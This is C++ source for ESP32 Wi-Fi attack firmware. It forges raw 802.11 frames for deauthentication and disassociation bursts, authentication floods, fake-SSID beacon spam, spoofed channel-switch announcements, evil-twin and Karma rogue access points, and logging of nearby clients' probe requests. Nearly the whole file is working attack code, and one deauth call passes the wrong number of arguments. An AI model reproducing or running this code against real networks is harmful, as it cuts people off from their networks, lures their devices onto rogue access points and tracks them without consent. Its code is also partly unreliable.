#include "attack_engine.h"
#include "packet_monitor.h"
#include "freertos/FreeRTOS.h"

const char* SPAM_SSIDS[] = {
  "Free WiFi", "MikroTik", "TP-Link", "IndiHome",
  "FBI Surveillance", "Get Free Internet", "TELKOM", "Biznet",
  "AndroidAP", "iPhone Hotspot", "HUAWEI", "ZTE",
  "Pretty Fly for WiFi", "Loading...", "Virus.exe", "Tell My WiFi Love Her",
  "Starbucks WiFi", "Airport Free WiFi", "Hotel Guest", "Public WiFi",
  "Cafe Guest", "Home WiFi", "Office WiFi", "Guest Network"
};
const int SPAM_COUNT = sizeof(SPAM_SSIDS) / sizeof(SPAM_SSIDS[0]);
int g_beaconMode = 0;
const char* LAB_BEACON_SSID = "Y2K_LAB";

static uint8_t g_labBssid[LAB_BSSID_COUNT][6];
static bool g_labBssidInit = false;
static uint16_t g_labIdx = 0;
static unsigned long g_labStart = 0;
static unsigned long g_labFpsSince = 0;
static uint32_t g_labFpsBase = 0;
static volatile uint32_t g_labFrames = 0;
static volatile uint32_t g_labRetries = 0;
static volatile uint32_t g_labDrops = 0;
static volatile uint32_t g_labFps = 0;
static uint8_t g_labClients[24][6];
static volatile uint8_t g_labClientCount = 0;
static portMUX_TYPE g_labMux = portMUX_INITIALIZER_UNLOCKED;
static unsigned long g_floodFpsSince = 0;
static uint32_t g_floodFpsBase = 0;
static volatile uint32_t g_floodFps = 0;

const char* beaconModeName() {
  if (g_beaconMode == 1) return "BURST";
  if (g_beaconMode == 2) return "FLOOD";
  if (g_beaconMode == 3) return "LAB 2048";
  if (g_beaconMode == 4) return "SSID FLOOD";
  return "NORMAL";
}

void clientMonitorLog(const uint8_t* mac, int8_t rssi) {
  portENTER_CRITICAL(&g_clientMux);
  for (int i = 0; i < g_clientCount; i++) {
    if (memcmp(g_clients[i].mac, mac, 6) == 0) {
      g_clients[i].rssi = rssi;
      g_clients[i].packets++;
      g_clients[i].lastSeen = millis();
      portEXIT_CRITICAL(&g_clientMux);
      return;
    }
  }
  if (g_clientCount < CLIENT_MAX) {
    memcpy(g_clients[g_clientCount].mac, mac, 6);
    g_clients[g_clientCount].rssi = rssi;
    g_clients[g_clientCount].packets = 1;
    g_clients[g_clientCount].lastSeen = millis();
    g_clientCount++;
  }
  portEXIT_CRITICAL(&g_clientMux);
}

// ---------------------------------------------------------------------------
// Deauth / Disassoc frame  [PATCH 4] reason code parameter
// ---------------------------------------------------------------------------
void sendDeauthFrame(const uint8_t* dst, const uint8_t* bssid, uint8_t reason) {
  uint8_t frame[26] = {
    0xC0, 0x00, 0x00, 0x00,
    0,0,0,0,0,0,
    0,0,0,0,0,0,
    0,0,0,0,0,0,
    0x01, 0x00
  };
  memcpy(&frame[4],  dst,   6);
  memcpy(&frame[10], bssid, 6);
  memcpy(&frame[16], bssid, 6);
  frame[24] = reason;
  frame[25] = 0x00;

  sendWifiFrameAndCount(frame, sizeof(frame), true);
}

void sendDisassocFrame(const uint8_t* dst, const uint8_t* bssid, uint8_t reason) {
  uint8_t frame[26] = {
    0xA0, 0x00, 0x00, 0x00,
    0,0,0,0,0,0,
    0,0,0,0,0,0,
    0,0,0,0,0,0,
    0x00, 0x00
  };
  memcpy(&frame[4],  dst,   6);
  memcpy(&frame[10], bssid, 6);
  memcpy(&frame[16], bssid, 6);
  frame[24] = reason;
  frame[25] = 0x00;
  sendWifiFrameAndCount(frame, sizeof(frame), true);
}

void sendDeauthBurst(const uint8_t* bssid) {
  static const uint8_t bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  static const uint8_t reasons[] = { 0x07, 0x01, 0x07, 0x03, 0x06, 0x08 };
  for (int i = 0; i < cfg_deauth_burst; i++) {
    uint8_t reason = (cfg_deauth_reason > 0) ? (uint8_t)cfg_deauth_reason : reasons[i % 6];
    sendDeauthFrame(bcast, bssid, reason);
    sendDisassocFrame(bcast, bssid, reason);
    if (isVictimFound()) {
      uint8_t vm[6]; getVictimMac(vm);
      sendDeauthFrame(vm, bssid, reason);
      sendDisassocFrame(vm, bssid, reason);
    }
  }
}

void sendBroadcastDeauthOnChannel(uint8_t n) {
  esp_wifi_set_channel(n, WIFI_SECOND_CHAN_NONE);
  static const uint8_t bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  for (int i = 0; i < 6; i++) sendDeauthFrame(bcast, bcast);
}

void globalModeTick() {
  static unsigned long lastHop = 0;
  static uint8_t ch = 1;
  if (millis() - lastHop > (unsigned long)cfg_hop_interval_ms) {
    ch = (ch % 13) + 1;
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    lastHop = millis();
  }
  sendBroadcastDeauthOnChannel(ch);
}

// ---------------------------------------------------------------------------
// Auth flood
// ---------------------------------------------------------------------------
void sendAuthFrame(const uint8_t* srcMAC, const uint8_t* bssid) {
  uint8_t frame[30];
  memset(frame, 0, sizeof(frame));
  frame[0] = 0xB0; frame[1] = 0x00;
  memcpy(&frame[4],  bssid,  6);
  memcpy(&frame[10], srcMAC, 6);
  memcpy(&frame[16], bssid,  6);
  frame[24] = 0x00; frame[25] = 0x00;
  frame[26] = 0x01; frame[27] = 0x00;
  frame[28] = 0x00; frame[29] = 0x00;

  sendWifiFrameAndCount(frame, sizeof(frame), true);
}

void sendAuthFloodTick() {
  static unsigned long lastTx = 0;
  static uint8_t srcMAC[6] = {0xAA, 0xBB, 0xCC, 0x11, 0x22, 0x33};
  if (millis() - lastTx > 10) {
    for (int i = 0; i < cfg_auth_burst; i++) {
      srcMAC[3] = (uint8_t)random(256);
      srcMAC[4] = (uint8_t)random(256);
      srcMAC[5] = (uint8_t)random(256);
      sendAuthFrame(srcMAC, g_targetBSSID);
    }
    lastTx = millis();
  }
}

// ---------------------------------------------------------------------------
// Beacon spam  [PATCH 3] dengan RSN IE (WPA2)
// ---------------------------------------------------------------------------
void sendBeaconFrame(const char* ssid, const uint8_t* bssid, uint8_t ch, uint8_t akm) {
  uint8_t frame[160];
  int len = strlen(ssid);
  if (len > 32) len = 32;
  memset(frame, 0, sizeof(frame));

  frame[0] = 0x80; frame[1] = 0x00;         // FC: Beacon
  frame[2] = 0x00; frame[3] = 0x00;         // Duration
  memset(&frame[4], 0xFF, 6);               // DA: broadcast
  memcpy(&frame[10], bssid, 6);             // SA
  memcpy(&frame[16], bssid, 6);             // BSSID
  frame[22] = 0x00; frame[23] = 0x00;       // Sequence control

  int p = 32;
  frame[p++] = 0x64; frame[p++] = 0x00;     // Beacon interval
  frame[p++] = 0x11; frame[p++] = 0x04;     // Capability ESS + Privacy

  frame[p++] = 0x00;                        // SSID IE
  frame[p++] = (uint8_t)len;
  memcpy(&frame[p], ssid, len); p += len;

  frame[p++] = 0x01; frame[p++] = 0x08;     // Supported Rates IE
  frame[p++] = 0x82; frame[p++] = 0x84; frame[p++] = 0x8B; frame[p++] = 0x96;
  frame[p++] = 0x0C; frame[p++] = 0x12; frame[p++] = 0x18; frame[p++] = 0x24;

  frame[p++] = 0x03; frame[p++] = 0x01; frame[p++] = ch;   // DS Parameter IE

  frame[p++] = 0x30;                        // RSN IE (WPA2-PSK AES)
  frame[p++] = 0x14;                        // length = 20
  frame[p++] = 0x01; frame[p++] = 0x00;     // version 1
  frame[p++] = 0x00; frame[p++] = 0x0F; frame[p++] = 0xAC; frame[p++] = 0x04; // Group CCMP
  frame[p++] = 0x01; frame[p++] = 0x00;     // Pairwise count=1
  frame[p++] = 0x00; frame[p++] = 0x0F; frame[p++] = 0xAC; frame[p++] = 0x04; // Pairwise CCMP
  frame[p++] = 0x01; frame[p++] = 0x00;     // AKM count=1
  frame[p++] = 0x00; frame[p++] = 0x0F; frame[p++] = 0xAC; frame[p++] = akm;  // PSK/SAE
  frame[p++] = 0x00; frame[p++] = 0x00;     // RSN capabilities

  sendWifiFrameAndCount(frame, p, true);
}

void ssidFloodTick() {
  static uint16_t idx = 0;
  const uint8_t ch = 1;
  for (int n = 0; n < 8; n++) {
    char ssid[12];
    snprintf(ssid, sizeof(ssid), "Y2K_%04u", (unsigned)idx);
    uint8_t mac[6] = {0x02, 0x00, 0x00,
                      (uint8_t)((idx >> 8) & 0xFF),
                      (uint8_t)(idx & 0xFF), 0x11};
    sendBeaconFrame(ssid, mac, ch, 0x02);
    idx = (idx + 1) % SSID_FLOOD_COUNT;
  }
  unsigned long now = millis();
  if (now - g_floodFpsSince >= 1000) {
    uint32_t pkts = getPacketsSent();
    g_floodFps = (pkts - g_floodFpsBase) * 1000UL / (now - g_floodFpsSince);
    g_floodFpsBase = pkts;
    g_floodFpsSince = now;
    Serial.printf("[SSIDFLOOD] pkts=%u fps=%u heap=%u\n",
                  (unsigned)pkts, (unsigned)g_floodFps,
                  (unsigned)ESP.getFreeHeap());
  }
}

uint32_t getSsidFloodFps() { return g_floodFps; }

void sendBeaconSpamTick() {
  if (g_beaconMode == 4) { ssidFloodTick(); return; }
  static int idx = 0;
  static unsigned long lastHop = 0;
  static uint8_t chIdx = 0;
  static bool macInit = false;
  static uint8_t macPool[SPAM_COUNT][6];

  if (!macInit) {
    for (int i = 0; i < SPAM_COUNT; i++) {
      for (int j = 0; j < 6; j++) macPool[i][j] = (uint8_t)random(256);
      macPool[i][0] &= 0xFE;   // unicast
      macPool[i][0] |= 0x02;   // locally administered
    }
    macInit = true;
  }

  const uint8_t beaconChannels[] = {1, 6, 11};
  unsigned long dwell;
  int burstCount;
  if (g_beaconMode == 2) {
    dwell = 120; burstCount = 5;
  } else if (g_beaconMode == 1) {
    dwell = 250; burstCount = 3;
  } else {
    dwell = (cfg_beacon_hop_ms < 300) ? 300 : (unsigned long)cfg_beacon_hop_ms;
    burstCount = 1;
  }
  if (millis() - lastHop > dwell) {
    chIdx = (chIdx + 1) % 3;
    esp_wifi_set_channel(beaconChannels[chIdx], WIFI_SECOND_CHAN_NONE);
    lastHop = millis();
  }

  uint8_t ch = beaconChannels[chIdx];
  for (int burst = 0; burst < burstCount; burst++) {
    uint8_t akm = (idx % 3 == 0) ? 0x08 : 0x02; // WPA3 sesekali, dominan WPA2
    sendBeaconFrame(SPAM_SSIDS[idx], macPool[idx], ch, akm);
    idx = (idx + 1) % SPAM_COUNT;
  }
}

void labBeaconInit() {
  if (!g_labBssidInit) {
    for (int i = 0; i < LAB_BSSID_COUNT; i++) {
      for (int j = 0; j < 6; j++) g_labBssid[i][j] = (uint8_t)random(256);
      g_labBssid[i][0] &= 0xFE;
      g_labBssid[i][0] |= 0x02;
    }
    g_labBssidInit = true;
  }
  portENTER_CRITICAL(&g_labMux);
  g_labFrames = 0;
  g_labRetries = 0;
  g_labDrops = 0;
  g_labFps = 0;
  g_labClientCount = 0;
  g_labIdx = 0;
  portEXIT_CRITICAL(&g_labMux);
  g_labStart = millis();
  g_labFpsSince = g_labStart;
  g_labFpsBase = 0;
}

void labBeaconLogClient(const uint8_t* mac) {
  if (!mac || (mac[0] & 0x01)) return;
  portENTER_CRITICAL(&g_labMux);
  for (int i = 0; i < g_labClientCount; i++) {
    if (memcmp(g_labClients[i], mac, 6) == 0) {
      portEXIT_CRITICAL(&g_labMux);
      return;
    }
  }
  if (g_labClientCount < 24) {
    memcpy(g_labClients[g_labClientCount], mac, 6);
    g_labClientCount++;
  }
  portEXIT_CRITICAL(&g_labMux);
}

void labBeaconTick() {
  // LAB: 2048 BSSID stabil, channel 1 terkunci, 8 frame per tick.
  for (int n = 0; n < 8; n++) {
    uint16_t idx;
    uint8_t mac[6];
    portENTER_CRITICAL(&g_labMux);
    idx = g_labIdx;
    memcpy(mac, g_labBssid[idx], 6);
    g_labIdx = (g_labIdx + 1) % LAB_BSSID_COUNT;
    portEXIT_CRITICAL(&g_labMux);

    uint8_t frame[160];
    int len = strlen(LAB_BEACON_SSID);
    memset(frame, 0, sizeof(frame));
    frame[0] = 0x80; frame[1] = 0x00;
    frame[2] = 0x00; frame[3] = 0x00;
    memset(&frame[4], 0xFF, 6);
    memcpy(&frame[10], mac, 6);
    memcpy(&frame[16], mac, 6);
    frame[22] = 0x00; frame[23] = 0x00;
    int p = 32;
    frame[p++] = 0x64; frame[p++] = 0x00;
    frame[p++] = 0x11; frame[p++] = 0x04;
    frame[p++] = 0x00; frame[p++] = (uint8_t)len;
    memcpy(&frame[p], LAB_BEACON_SSID, len); p += len;
    frame[p++] = 0x01; frame[p++] = 0x08;
    frame[p++] = 0x82; frame[p++] = 0x84; frame[p++] = 0x8B; frame[p++] = 0x96;
    frame[p++] = 0x0C; frame[p++] = 0x12; frame[p++] = 0x18; frame[p++] = 0x24;
    frame[p++] = 0x03; frame[p++] = 0x01; frame[p++] = 0x01;
    frame[p++] = 0x30; frame[p++] = 0x14;
    frame[p++] = 0x01; frame[p++] = 0x00;
    frame[p++] = 0x00; frame[p++] = 0x0F; frame[p++] = 0xAC; frame[p++] = 0x04;
    frame[p++] = 0x01; frame[p++] = 0x00;
    frame[p++] = 0x00; frame[p++] = 0x0F; frame[p++] = 0xAC; frame[p++] = 0x04;
    frame[p++] = 0x01; frame[p++] = 0x00;
    frame[p++] = 0x00; frame[p++] = 0x0F; frame[p++] = 0xAC; frame[p++] = 0x02;
    frame[p++] = 0x00; frame[p++] = 0x00;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, p, true);
    if (err != ESP_OK) {
      portENTER_CRITICAL(&g_labMux);
      g_labRetries++;
      portEXIT_CRITICAL(&g_labMux);
      err = esp_wifi_80211_tx(WIFI_IF_AP, frame, p, true);
    }
    portENTER_CRITICAL(&g_labMux);
    if (err == ESP_OK) g_labFrames++;
    else g_labDrops++;
    portEXIT_CRITICAL(&g_labMux);
  }

  unsigned long now = millis();
  if (now - g_labFpsSince >= 1000) {
    uint32_t frames;
    portENTER_CRITICAL(&g_labMux);
    frames = g_labFrames;
    portEXIT_CRITICAL(&g_labMux);
    g_labFps = (frames - g_labFpsBase) * 1000UL / (now - g_labFpsSince);
    g_labFpsBase = frames;
    g_labFpsSince = now;
    Serial.printf("[LAB] frames=%u fps=%u retry=%u drop=%u heap=%u clients=%u\n",
                  (unsigned)getLabFramesSent(), (unsigned)getLabFramesPerSec(),
                  (unsigned)getLabRetries(), (unsigned)getLabDrops(),
                  (unsigned)ESP.getFreeHeap(), (unsigned)getLabClients());
  }
}

unsigned long labBeaconElapsedMs() {
  return g_labStart ? (millis() - g_labStart) : 0;
}

uint32_t getLabFramesSent() { uint32_t v; portENTER_CRITICAL(&g_labMux); v=g_labFrames; portEXIT_CRITICAL(&g_labMux); return v; }
uint32_t getLabFramesPerSec() { uint32_t v; portENTER_CRITICAL(&g_labMux); v=g_labFps; portEXIT_CRITICAL(&g_labMux); return v; }
uint32_t getLabRetries() { uint32_t v; portENTER_CRITICAL(&g_labMux); v=g_labRetries; portEXIT_CRITICAL(&g_labMux); return v; }
uint32_t getLabDrops() { uint32_t v; portENTER_CRITICAL(&g_labMux); v=g_labDrops; portEXIT_CRITICAL(&g_labMux); return v; }
uint32_t getLabClients() { uint32_t v; portENTER_CRITICAL(&g_labMux); v=g_labClientCount; portEXIT_CRITICAL(&g_labMux); return v; }

// ---------------------------------------------------------------------------
// CSA Attack - Channel Switch Announcement  [PATCH 2]
// ---------------------------------------------------------------------------
void sendCSABeacon(const uint8_t* bssid, const char* ssid,
                   uint8_t curCh, uint8_t newCh, uint8_t count) {
  uint8_t frame[128];
  int len = strlen(ssid);
  if (len > 32) len = 32;
  int p = 0;

  frame[p++] = 0x80; frame[p++] = 0x00;                 // Beacon
  frame[p++] = 0x00; frame[p++] = 0x00;
  memset(&frame[p], 0xFF, 6); p += 6;                    // DA broadcast
  memcpy(&frame[p], bssid, 6); p += 6;                   // SA = BSSID
  memcpy(&frame[p], bssid, 6); p += 6;                   // BSSID
  frame[p++] = 0x00; frame[p++] = 0x00;                  // Seq

  for (int i = 0; i < 8; i++) frame[p++] = 0x00;         // Timestamp
  frame[p++] = 0x64; frame[p++] = 0x00;                  // Beacon interval
  frame[p++] = 0x11; frame[p++] = 0x04;                  // Capability ESS+Privacy

  frame[p++] = 0x00;                                     // SSID
  frame[p++] = (uint8_t)len;
  memcpy(&frame[p], ssid, len); p += len;

  frame[p++] = 0x01; frame[p++] = 0x08;                  // Supported rates
  frame[p++] = 0x82; frame[p++] = 0x84; frame[p++] = 0x8B; frame[p++] = 0x96;
  frame[p++] = 0x0C; frame[p++] = 0x12; frame[p++] = 0x18; frame[p++] = 0x24;

  frame[p++] = 0x03; frame[p++] = 0x01; frame[p++] = curCh;   // DS Parameter

  frame[p++] = 0x25;                                     // CSA IE
  frame[p++] = 0x03;
  frame[p++] = 0x01;
  frame[p++] = newCh;
  frame[p++] = count;

  sendWifiFrameAndCount(frame, p, true);
}

void sendCSAActionFrame(const uint8_t* dst, const uint8_t* bssid,
                        uint8_t newCh, uint8_t count) {
  uint8_t frame[64];
  int p = 0;

  frame[p++] = 0xD0; frame[p++] = 0x00;                 // Action
  frame[p++] = 0x00; frame[p++] = 0x00;
  memcpy(&frame[p], dst, 6); p += 6;
  memcpy(&frame[p], bssid, 6); p += 6;
  memcpy(&frame[p], bssid, 6); p += 6;
  frame[p++] = 0x00; frame[p++] = 0x00;

  frame[p++] = 0x00;                                    // Category: Spectrum Mgmt
  frame[p++] = 0x04;                                    // Action: CSA

  frame[p++] = 0x25; frame[p++] = 0x03;
  frame[p++] = 0x01;
  frame[p++] = newCh;
  frame[p++] = count;

  sendWifiFrameAndCount(frame, p, true);
}

void sendCSATick() {
  static unsigned long lastTx = 0;
  if (millis() - lastTx < 25) return;
  lastTx = millis();

  static const uint8_t fakeChTable[] = { 1, 6, 11, 13, 3, 9 };
  static uint8_t fakeChIdx = 0;
  uint8_t newCh;
  do {
    newCh = fakeChTable[fakeChIdx++ % (sizeof(fakeChTable))];
  } while (newCh == g_targetChannel);
  uint8_t count = 1;

  sendCSABeacon(g_targetBSSID, g_csaTargetSSID, g_targetChannel, newCh, count);

  if (isVictimFound()) {
    uint8_t vm[6]; getVictimMac(vm);
    sendCSAActionFrame(vm, g_targetBSSID, newCh, count);
  }
}

// ---------------------------------------------------------------------------
// Sniffer
// ---------------------------------------------------------------------------
void packetSniffer_cb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA) return;
  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  uint8_t* p = pkt->payload;
  uint16_t sig_len = pkt->rx_ctrl.sig_len;

  if (sig_len < 24) return;

  if (type == WIFI_PKT_MGMT) {
    uint8_t subtype = (p[0] >> 4) & 0x0F;

    if (getAttackMode() == ATK_BEACON_LAB) {
      int off = -1;
      if (subtype == 0x04 && sig_len >= 26 && p[24] == 0x00) off = 24;
      else if (subtype == 0x00 && sig_len >= 30 && p[28] == 0x00) off = 28;
      if (off >= 0 && p[off + 1] == strlen(LAB_BEACON_SSID) &&
          memcmp(&p[off + 2], LAB_BEACON_SSID, p[off + 1]) == 0) {
        labBeaconLogClient(&p[10]);
      }
    }

    // Deteksi deauthentication/disassociation frame di sekitar (passive monitor).
    if (subtype == 0x0C || subtype == 0x0A) {
      if (sig_len >= 26) {
        uint16_t reason = (uint16_t)p[24] | ((uint16_t)p[25] << 8);
        packetMonitorLog(subtype == 0x0A, &p[10], &p[4],
                         (uint8_t)reason, pkt->rx_ctrl.channel, pkt->rx_ctrl.rssi);
      }
    }

    if (getAttackMode() == ATK_PROBE) {
      if (subtype != 4) return;
      if (sig_len < 26) return;
      if (p[24] != 0x00) return;
      int len = p[25];
      if (len > 32) return;
      if (sig_len < 26 + len) return;

      portENTER_CRITICAL(&g_probeLogMux);
      for (int i = 0; i < g_probeLogCount; i++) {
        int e = (g_probeLogHead - g_probeLogCount + i + PROBE_LOG_SIZE) % PROBE_LOG_SIZE;
        if (memcmp(g_probeLog[e].mac, &p[10], 6) == 0) {
          g_probeLog[e].rssi = pkt->rx_ctrl.rssi;
          g_probeLog[e].count++;
          if (len > 0) {
            memset(g_probeLog[e].ssid, 0, 33);
            memcpy(g_probeLog[e].ssid, &p[26], len);
          }
          portEXIT_CRITICAL(&g_probeLogMux);
          return;
        }
      }
      int idx = g_probeLogHead;
      memcpy(g_probeLog[idx].mac, &p[10], 6);
      memset(g_probeLog[idx].ssid, 0, 33);
      if (len > 0) memcpy(g_probeLog[idx].ssid, &p[26], len);
      g_probeLog[idx].ssid[32] = 0;
      g_probeLog[idx].rssi = pkt->rx_ctrl.rssi;
      g_probeLog[idx].count = 1;
      g_probeLogHead = (g_probeLogHead + 1) % PROBE_LOG_SIZE;
      if (g_probeLogCount < PROBE_LOG_SIZE) g_probeLogCount++;
      portEXIT_CRITICAL(&g_probeLogMux);
      return;
    }

    if (getAttackMode() == ATK_KARMA) {
      if (subtype != 4) return;
      if (sig_len < 26) return;
      if (p[24] != 0x00) return;
      int len = p[25];
      if (len > 32) return;
      if (sig_len < 26 + len) return;

      const uint8_t* srcMAC = &p[10];
      int8_t rssi = pkt->rx_ctrl.rssi;

      karmaLogClient(srcMAC, rssi);

      if (len > 0) {
        char probedSSID[33];
        memcpy(probedSSID, &p[26], len);
        probedSSID[len] = 0;
        karmaLogSSID(probedSSID);

        if (g_karmaActiveMode) {
          static unsigned long lastResp = 0;
          if (millis() - lastResp > 50) {
            lastResp = millis();
            sendKarmaProbeResponse(srcMAC, probedSSID);
          }
        }
      } else {
        if (g_karmaActiveMode) {
          static unsigned long lastResp = 0;
          if (millis() - lastResp > 100) {
            lastResp = millis();
            for (int i = 0; i < CURATED_COUNT; i++) {
              sendKarmaProbeResponse(srcMAC, CURATED_SSIDS[i]);
            }
          }
        }
      }
      return;
    }
  }

  // Victim tracking untuk DEAUTH, EVIL_TWIN, dan CSA
  AttackMode am = getAttackMode();
  if (am == ATK_DEAUTH_TARGET ||
      am == ATK_EVIL_TWIN ||
      am == ATK_CSA) {
    uint8_t* addr1 = &p[4];
    uint8_t* addr2 = &p[10];
    uint8_t* addr3 = &p[16];
    if (memcmp(addr1, g_targetBSSID, 6) == 0 ||
        memcmp(addr2, g_targetBSSID, 6) == 0 ||
        memcmp(addr3, g_targetBSSID, 6) == 0) {
      if (memcmp(addr2, g_targetBSSID, 6) != 0 && (addr2[0] & 0x01) == 0) {
        uint8_t vm[6]; bool vf = isVictimFound();
        if (vf) getVictimMac(vm);
        if (!vf || memcmp(vm, addr2, 6) != 0) {
          setVictimMac(addr2);
          setVictimFound(true);
        }
      }
    }
  }

  if (getAttackMode() == ATK_CLIENT_MONITOR && type == WIFI_PKT_DATA) {
    uint8_t* a1 = &p[4];
    uint8_t* a2 = &p[10];
    uint8_t* a3 = &p[16];
    if (memcmp(a1, g_targetBSSID, 6) == 0 ||
        memcmp(a2, g_targetBSSID, 6) == 0 ||
        memcmp(a3, g_targetBSSID, 6) == 0) {
      const uint8_t* cand[2] = { a1, a2 };
      for (int i = 0; i < 2; i++) {
        if (memcmp(cand[i], g_targetBSSID, 6) != 0 &&
            (cand[i][0] & 0x01) == 0 &&
            cand[i][0] != 0xFF) {
          clientMonitorLog(cand[i], pkt->rx_ctrl.rssi);
        }
      }
    }
  }
}

// ---------------------------------------------------------------------------
// FreeRTOS Attack Task
// ---------------------------------------------------------------------------
void attackTask(void* param) {
  (void)param;
  while (true) {
    switch (getAttackMode()) {
      case ATK_DEAUTH_TARGET: {
        static unsigned long lastTx = 0;
        if (millis() - lastTx > 15) {
          sendDeauthBurst(g_targetBSSID);
          lastTx = millis();
        }
        break;
      }
      case ATK_DEAUTH_GLOBAL:
        globalModeTick();
        break;
      case ATK_AUTH_FLOOD:
        sendAuthFloodTick();
        break;
      case ATK_EVIL_TWIN: {
        static unsigned long lastTx = 0;
        if (!g_evilTwinCoop && millis() - evilTwinStartTime > 1000) {
          if (WiFi.softAPgetStationNum() == 0 && millis() - lastTx > 15) {
            sendDeauthBurst(g_targetBSSID);
            lastTx = millis();
          }
        }
        break;
      }
      case ATK_BEACON:
        sendBeaconSpamTick();
        break;
      case ATK_BEACON_LAB:
        labBeaconTick();
        break;
      case ATK_CSA:
        sendCSATick();
        break;
      case ATK_CLIENT_MONITOR:
        break;
      case ATK_PROBE: {
        static unsigned long lastHop = 0;
        static uint8_t hopIdx = 0;
        const uint8_t hopChannels[] = {1, 6, 11};
        if (millis() - lastHop > 500) {
          hopIdx = (hopIdx + 1) % 3;
          esp_wifi_set_channel(hopChannels[hopIdx], WIFI_SECOND_CHAN_NONE);
          lastHop = millis();
        }
        break;
      }
      case ATK_KARMA: {
        static unsigned long lastHop = 0;
        static uint8_t hopIdx = 0;
        const uint8_t hopChannels[] = {1, 6, 11};
        if (millis() - lastHop > 300) {
          hopIdx = (hopIdx + 1) % 3;
          esp_wifi_set_channel(hopChannels[hopIdx], WIFI_SECOND_CHAN_NONE);
          lastHop = millis();
        }
        break;
      }
      default:
        break;
    }
    vTaskDelay(10 / portTICK_PERIOD_MS);
  }
}
